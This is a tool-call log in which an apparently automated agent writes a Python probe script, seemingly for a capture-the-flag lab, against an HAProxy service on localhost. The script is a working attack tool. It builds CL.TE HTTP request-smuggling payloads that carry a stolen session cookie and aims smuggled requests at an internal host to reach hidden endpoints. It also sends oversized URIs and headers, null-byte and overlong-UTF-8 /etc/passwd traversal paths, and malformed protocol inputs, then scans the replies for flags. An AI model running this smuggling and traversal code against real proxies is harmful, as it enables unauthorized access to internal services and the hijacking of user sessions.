# Tool Call Report: write_file

## Basic Info

- **Tool**: write_file
- **Task**: 1-20
- **Identifier**: write_h20_haproxy_error_probe
- **Call ID**: 3JG6DuOLcVLEAVxbN2C57IIjFJR

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
content: |-
    import socket, re, time, ssl

    TARGET = ("127.0.0.1", 32852)

    def recv_t(sock, dur):
        sock.settimeout(0.2)
        data = b""
        end = time.time() + dur
        while time.time() < end:
            try:
                c = sock.recv(8192)
                if not c: break
                data += c
            except socket.timeout:
                continue
            except: break
        return data

    def login_ka():
        s = socket.create_connection(TARGET, timeout=3)
        s.setsockopt(socket.IPPROTO_TCP, socket.TCP_NODELAY, 1)
        body = b"username=test&password=test"
        req = b"POST /login HTTP/1.1\r\nHost: 127.0.0.1:32852\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 27\r\nConnection: keep-alive\r\n\r\n" + body
        s.sendall(req)
        r = recv_t(s, 1.5)
        m = re.search(rb"Set-Cookie:\s*(session=[^;\r\n]+)", r)
        return s, (m.group(1).decode() if m else None)

    def make_smuggle(smuggled_bytes):
        outer_body = b"0\r\n\r\n" + smuggled_bytes
        outer = (b"POST / HTTP/1.1\r\nHost: 127.0.0.1:32852\r\nContent-Type: application/x-www-form-urlencoded\r\n"
                 b"Transfer-Encoding: chunked\r\nContent-Length: " + str(len(outer_body)).encode() +
                 b"\r\nConnection: keep-alive\r\n\r\n" + outer_body)
        return outer

    KNOWN_CLS = {"3090","3170","207","4115","5040","5293","734","7764","153","199","452","265","300","0","167","271","342","3168","3456","337","231"}

    def analyze(data, label):
        d = data.decode("latin-1", errors="replace")
        sts = re.findall(r"HTTP/1\.[01] (\d{3})", d)
        cls = re.findall(r"Content-Length:\s*(\d+)", d)
        flags = re.findall(r"flag\{[^}]+\}", d, re.I)
        unknown = [c for c in cls if c not in KNOWN_CLS]
        # Check for URI reflection in response
        uri_reflect = re.findall(r"(?:<h1>|<p>|<address>|<title>)\s*[^<]*(?:/(?:flag|admin|secret|wifi|dashboard|internal)[^\s<]*)", d, re.I)
        print(f"  {label}: sts={sts} CLs={cls}", end="")
        if flags:
            print(f" [!!!] FLAG: {flags}")
        elif unknown:
            print(f" [NEW] CL: {unknown}")
        elif uri_reflect:
            print(f" [!] URI reflected: {uri_reflect[:3]}")
        else:
            print(" (known)")
        return d, sts, cls, flags, unknown

    print("=" * 60)
    print("H20: HAProxy Error Reflection & Protocol Boundary Probe")
    print("=" * 60)

    # P1: Trigger HAProxy 502/503 - send extremely long URI
    print("\n[P1] Extremely long URI (8KB) to trigger HAProxy buffer/timeout")
    s = socket.create_connection(TARGET, timeout=5)
    long_path = "/" + "A" * 8000
    req = f"GET {long_path} HTTP/1.1\r\nHost: 127.0.0.1:32852\r\nConnection: close\r\n\r\n".encode()
    s.sendall(req)
    data = recv_t(s, 3)
    s.close()
    d, _, _, flags, unk = analyze(data, "LONG-URI-8K")
    if flags: print(f"  FLAG FOUND!")
    # Show error page body
    parts = re.split(r"(?=HTTP/1\.[01] \d{3})", d.decode("latin-1", errors="replace"))
    for p in parts:
        if p.startswith("HTTP"):
            hdr_end = p.find("\r\n\r\n")
            if hdr_end > 0:
                body = p[hdr_end+4:]
                if body:
                    print(f"  body[:400]: {repr(body[:400])}")

    # P1b: Trigger with very long header value
    print("\n[P1b] Extremely long header value (16KB)")
    s = socket.create_connection(TARGET, timeout=5)
    req = (b"GET /login HTTP/1.1\r\nHost: 127.0.0.1:32852\r\nX-Long: " + b"B" * 16000 + b"\r\nConnection: close\r\n\r\n")
    s.sendall(req)
    data = recv_t(s, 3)
    s.close()
    d, _, _, flags, unk = analyze(data, "LONG-HEADER-16K")
    if flags: print(f"  FLAG FOUND!")
    parts = re.split(r"(?=HTTP/1\.[01] \d{3})", d.decode("latin-1", errors="replace"))
    for p in parts:
        if p.startswith("HTTP"):
            hdr_end = p.find("\r\n\r\n")
            if hdr_end > 0:
                body = p[hdr_end+4:]
                if body and ("502" in p[:hdr_end] or "503" in p[:hdr_end] or "timeout" in body.lower()):
                    print(f"  ERROR page body[:500]: {repr(body[:500])}")

    # P1c: Incomplete request (send partial then wait) - trigger HAProxy timeout
    print("\n[P1c] Incomplete request (no final \\r\\n\\r\\n, wait for timeout)")
    s = socket.create_connection(TARGET, timeout=10)
    s.setsockopt(socket.IPPROTO_TCP, socket.TCP_NODELAY, 1)
    s.sendall(b"GET /UNIQUE_TIMEOUT_MARKER_99 HTTP/1.1\r\nHost: 127.0.0.1:32852\r\n")
    # Don't send final CRLF - wait for HAProxy timeout
    data = recv_t(s, 15)
    s.close()
    d, _, _, flags, unk = analyze(data, "TIMEOUT-INCOMPLETE")
    if d:
        print(f"  total={len(data)}B body: {repr(d[:600])}")
    else:
        print(f"  total=0B (connection dropped silently)")

    # P1d: Request with null bytes in URI (HAProxy may reject differently)
    print("\n[P1d] Null byte in URI")
    s = socket.create_connection(TARGET, timeout=5)
    req = b"GET /flag%00admin HTTP/1.1\r\nHost: 127.0.0.1:32852\r\nConnection: close\r\n\r\n"
    s.sendall(req)
    data = recv_t(s, 2)
    s.close()
    d, _, _, flags, unk = analyze(data, "NULL-URI")
    parts = re.split(r"(?=HTTP/1\.[01] \d{3})", d.decode("latin-1", errors="replace"))
    for p in parts:
        if p.startswith("HTTP"):
            hdr_end = p.find("\r\n\r\n")
            body = p[hdr_end+4:] if hdr_end > 0 else ""
            if "haproxy" in body.lower() or "502" in p[:hdr_end] or "503" in p[:hdr_end]:
                print(f"  HAProxy error body[:400]: {repr(body[:400])}")

    # P2: OPTIONS * full body (known CL=0 but verify)
    print("\n[P2] OPTIONS * direct - confirm body")
    s = socket.create_connection(TARGET, timeout=3)
    req = b"OPTIONS * HTTP/1.1\r\nHost: 127.0.0.1:32852\r\nConnection: close\r\n\r\n"
    s.sendall(req)
    data = recv_t(s, 2)
    s.close()
    print(f"  OPTIONS * raw: {repr(data)}")

    # P3: TLS ClientHello raw bytes to non-TLS port
    print("\n[P3] TLS ClientHello to HTTP port (protocol mismatch)")
    # Minimal TLS 1.2 ClientHello
    tls_hello = bytes([
        0x16, 0x03, 0x01,  # Record header: handshake, TLS 1.0
        0x00, 0x00, 0x39,  # Length 57
        0x01,              # ClientHello
        0x00, 0x00, 0x35,  # Handshake length
        0x03, 0x03,        # TLS 1.2
    ]) + b'\x00' * 32 + bytes([  # Random
        0x00,              # Session ID length
        0x00, 0x02,        # Cipher suites length
        0x00, 0x2f,        # TLS_RSA_WITH_AES_128_CBC_SHA
        0x01,              # Compression methods length
        0x00,              # null
        0x00, 0x00,        # Extensions length
    ])
    try:
        s = socket.create_connection(TARGET, timeout=5)
        s.sendall(tls_hello)
        data = recv_t(s, 3)
        s.close()
        print(f"  TLS-Hello response: {repr(data[:200])}")
        # Check if HAProxy sends a TLS alert or HTTP error
        if data and data[0] == 0x15:
            print("  [!] TLS Alert from HAProxy (SSL termination detected)")
        elif data and b"HTTP" in data:
            print("  [i] HTTP error response to TLS bytes")
            print(f"  {repr(data[:400])}")
    except Exception as e:
        print(f"  TLS probe error: {e}")

    # P4: Smuggled GET with empty Host
    print("\n[P4] Smuggled GET with empty Host header")
    sock, cookie = login_ka()
    if cookie:
        smug = b"GET /wifi_settings HTTP/1.1\r\nHost:\r\nCookie: " + cookie.encode() + b"\r\nConnection: keep-alive\r\n\r\n"
        sock.sendall(make_smuggle(smug))
        time.sleep(0.3)
        data = recv_t(sock, 4)
        sock.close()
        d, sts, cls, flags, unk = analyze(data, "SMUG-EMPTY-HOST")
        if flags: print(f"  [!!!] FLAG: {flags}")
        # Show second response body
        parts = re.split(r"(?=HTTP/1\.[01] \d{3})", d.decode("latin-1", errors="replace"))
        for i, p in enumerate(parts):
            if p.startswith("HTTP") and i == 2:
                hdr_end = p.find("\r\n\r\n")
                body = p[hdr_end+4:] if hdr_end > 0 else ""
                print(f"  [resp2] body[:300]: {repr(body[:300])}")

    # P5: Smuggled GET with Host: 172.18.0.5:8001
    print("\n[P5] Smuggled GET Host:172.18.0.5:8001")
    sock, cookie = login_ka()
    if cookie:
        smug = b"GET / HTTP/1.1\r\nHost: 172.18.0.5:8001\r\nCookie: " + cookie.encode() + b"\r\nConnection: keep-alive\r\n\r\n"
        sock.sendall(make_smuggle(smug))
        time.sleep(0.3)
        data = recv_t(sock, 4)
        sock.close()
        d, sts, cls, flags, unk = analyze(data, "SMUG-INTERNAL-HOST")
        if flags: print(f"  [!!!] FLAG: {flags}")
        parts = re.split(r"(?=HTTP/1\.[01] \d{3})", d.decode("latin-1", errors="replace"))
        for i, p in enumerate(parts):
            if p.startswith("HTTP") and i >= 2:
                hdr_end = p.find("\r\n\r\n")
                body = p[hdr_end+4:] if hdr_end > 0 else ""
                print(f"  [resp{i}] sts+CL: {p[:hdr_end]}")
                if body: print(f"  [resp{i}] body[:200]: {repr(body[:200])}")

    # P6: Direct connection to 172.18.0.5:8001 (may not be routable but try)
    print("\n[P6] Direct TCP to 172.18.0.5:8001")
    try:
        s = socket.create_connection(("172.18.0.5", 8001), timeout=3)
        req = b"GET /devices/wifi_chipset/status HTTP/1.1\r\nHost: internal.router\r\nConnection: close\r\n\r\n"
        s.sendall(req)
        data = recv_t(s, 3)
        s.close()
        print(f"  Direct:172.18.0.5:8001 total={len(data)}B")
        if data:
            print(f"  {repr(data[:500])}")
        flags = re.findall(rb"flag\{[^}]+\}", data, re.I)
        if flags: print(f"  [!!!] FLAG: {flags}")
    except Exception as e:
        print(f"  Cannot reach 172.18.0.5:8001: {e}")

    # P7: Smuggled request with very long path (trigger HAProxy URI length limit)
    print("\n[P7] Smuggled GET with 8KB path (HAProxy URI buffer overflow)")
    sock, cookie = login_ka()
    if cookie:
        long_path = "/" + "C" * 7000
        smug = f"GET {long_path} HTTP/1.1\r\nHost: 127.0.0.1:32852\r\nCookie: {cookie}\r\nConnection: keep-alive\r\n\r\n".encode()
        sock.sendall(make_smuggle(smug))
        time.sleep(0.3)
        data = recv_t(sock, 4)
        sock.close()
        d, sts, cls, flags, unk = analyze(data, "SMUG-LONG-PATH-7K")
        if flags: print(f"  [!!!] FLAG: {flags}")
        # Check for HAProxy error in second response
        parts = re.split(r"(?=HTTP/1\.[01] \d{3})", d.decode("latin-1", errors="replace"))
        for i, p in enumerate(parts):
            if p.startswith("HTTP") and i >= 2:
                hdr_end = p.find("\r\n\r\n")
                body = p[hdr_end+4:] if hdr_end > 0 else ""
                if "haproxy" in body.lower() or "414" in p[:hdr_end] or "502" in p[:hdr_end]:
                    print(f"  [resp{i}] HAProxy/error: {repr(body[:400])}")

    # P8: Send HTTP/0.9 style (just path, no HTTP version)
    print("\n[P8] HTTP/0.9 request (path only, no headers)")
    s = socket.create_connection(TARGET, timeout=3)
    s.sendall(b"/login\r\n")
    data = recv_t(s, 2)
    s.close()
    print(f"  HTTP/0.9: total={len(data)}B {repr(data[:200])}")

    # P9: Zero-width space / unicode normalization in path
    print("\n[P9] Unicode path variants that HAProxy might handle differently")
    variants = [
        b"/login\u200b HTTP/1.1",  # zero-width space
        b"/%c0%af/etc/passwd HTTP/1.1",  # overlong UTF-8
        b"/login\xef\xbb\xbf HTTP/1.1",  # BOM
    ]
    for v in variants:
        s = socket.create_connection(TARGET, timeout=3)
        req = v + b"\r\nHost: 127.0.0.1:32852\r\nConnection: close\r\n\r\n"
        s.sendall(req)
        data = recv_t(s, 2)
        s.close()
        d, sts, cls, flags, unk = analyze(data, f"UNICODE-{repr(v[:30])}")
        if flags: print(f"  [!!!] FLAG: {flags}")

    # P10: HEAD request body extraction via CL.TE smuggling trick
    # Trick: smuggle a GET (not HEAD) to /login with auth, then immediately follow with HEAD
    # The HEAD 500/265 might be readable if we use GET on the same endpoint
    print("\n[P10] GET /wifi_settings auth (to compare with HEAD 500 behavior)")
    sock, cookie = login_ka()
    if cookie:
        # First verify normal GET works
        smug = (f"GET /wifi_settings HTTP/1.1\r\nHost: 127.0.0.1:32852\r\nCookie: {cookie}\r\n"
                f"Connection: keep-alive\r\n\r\n").encode()
        sock.sendall(make_smuggle(smug))
        time.sleep(0.3)
        data = recv_t(sock, 4)
        sock.close()
        d, sts, cls, flags, unk = analyze(data, "GET-wifi-smug")
        if flags: print(f"  [!!!] FLAG: {flags}")

    print("\n" + "=" * 60)
    print("[DONE]")
file: /tmp/h20_haproxy_error.py
force: true
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] [write_file] start writing file: /tmp/h20_haproxy_error.py
[info] [write_file] write success. file: /tmp/h20_haproxy_error.py
[info] [write_file] content length: 11649 bytes
[info] [write_file] parent directory: /tmp/
[info] [write_file] file stat size: 11649, mod_time: 2026-12-04 12:49:01.537837653 +0800 CST
``````````

## STDERR

(empty)
